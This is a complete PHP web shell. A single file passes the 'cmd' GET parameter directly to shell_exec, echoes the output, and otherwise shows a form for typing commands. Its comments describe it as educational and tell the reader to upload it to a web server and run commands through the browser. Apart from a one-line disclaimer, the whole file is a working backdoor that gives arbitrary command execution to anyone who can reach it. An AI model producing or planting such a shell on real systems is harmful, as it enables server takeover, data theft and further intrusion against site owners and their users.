<?php
// Disclaimer: This code is for educational purposes only.
// Unauthorized access or damage to computer systems is illegal and unethical.

// Simple PHP Web Shell
// Usage: Upload this file to a web server and access it via a browser.
// Commands can be executed via the 'cmd' GET parameter.

if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
    echo "<pre>";
    echo shell_exec($cmd); // Execute the command
    echo "</pre>";
} else {
    echo "<form method=\"GET\">";
    echo "<input type=\"text\" name=\"cmd\" placeholder=\"Enter command\" size=\"50\">";
    echo "<input type=\"submit\" value=\"Execute\">";
    echo "</form>";
    echo "<pre>Usage: ?cmd=your_command_here</pre>";
}
?>